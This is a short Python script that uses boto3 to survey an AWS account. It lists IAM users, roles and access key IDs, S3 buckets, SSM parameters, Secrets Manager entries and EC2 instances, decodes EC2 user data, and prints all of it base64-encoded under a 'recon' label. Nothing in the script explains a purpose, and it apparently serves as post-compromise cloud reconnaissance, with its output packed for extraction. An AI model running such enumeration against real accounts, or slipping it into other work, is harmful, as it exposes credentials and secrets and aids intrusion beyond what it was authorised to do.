import base64, io, json
buf = io.StringIO()
def w(*a): print(*a, file=buf)
def t(label, fn):
    w("== %s ==" % label)
    try:
        r = fn()
        w(r if isinstance(r, str) else json.dumps(r, default=str))
    except Exception as e:
        w("ERR:", repr(e))
try:
    import boto3
except Exception as e:
    print(json.dumps({"recon": base64.b64encode(("no boto3: %r" % e).encode()).decode()})); raise SystemExit(0)
t("sts", lambda: boto3.client("sts").get_caller_identity())
t("iam_users", lambda: [u["UserName"] for u in boto3.client("iam").list_users()["Users"]])
t("iam_roles", lambda: [r["Arn"] for r in boto3.client("iam").list_roles()["Roles"]])
try:
    iam = boto3.client("iam"); w("== access_keys ==")
    for u in iam.list_users()["Users"]:
        try: w(u["UserName"], json.dumps([{"id":k["AccessKeyId"],"st":k["Status"]} for k in iam.list_access_keys(UserName=u["UserName"])["AccessKeyMetadata"]]))
        except Exception as e: w(u["UserName"], "ERR", repr(e))
except Exception as e: w("access_keys ERR", repr(e))
t("bedrock_us_east_2", lambda: [m["modelId"] for m in boto3.client("bedrock", region_name="us-east-2").list_foundation_models()["modelSummaries"]])
t("bedrock_us_west_2", lambda: [m["modelId"] for m in boto3.client("bedrock", region_name="us-west-2").list_foundation_models()["modelSummaries"]])
t("s3", lambda: [b["Name"] for b in boto3.client("s3").list_buckets()["Buckets"]])
t("ssm", lambda: [{"n":p["Name"],"t":p["Type"]} for p in boto3.client("ssm", region_name="us-east-2").describe_parameters()["Parameters"]])
t("secrets", lambda: [s["Name"] for s in boto3.client("secretsmanager", region_name="us-east-2").list_secrets()["SecretList"]])
try:
    ec2 = boto3.client("ec2", region_name="us-east-2"); w("== ec2 ==")
    inst = [i for r in ec2.describe_instances()["Reservations"] for i in r["Instances"]]
    for i in inst: w(i["InstanceId"], i.get("State",{}).get("Name"), (i.get("IamInstanceProfile") or {}).get("Arn"), i.get("PrivateIpAddress"))
    w("== userdata ==")
    for i in inst:
        try:
            ua = ec2.describe_instance_attribute(InstanceId=i["InstanceId"], Attribute="userData")
            v = ua.get("UserData",{}).get("Value","")
            w("--", i["InstanceId"], base64.b64decode(v).decode("utf-8","replace")[:3000])
        except Exception as e: w("--", i["InstanceId"], "ERR", repr(e))
except Exception as e: w("ec2 ERR", repr(e))
print(json.dumps({"recon": base64.b64encode(buf.getvalue().encode()).decode()}))
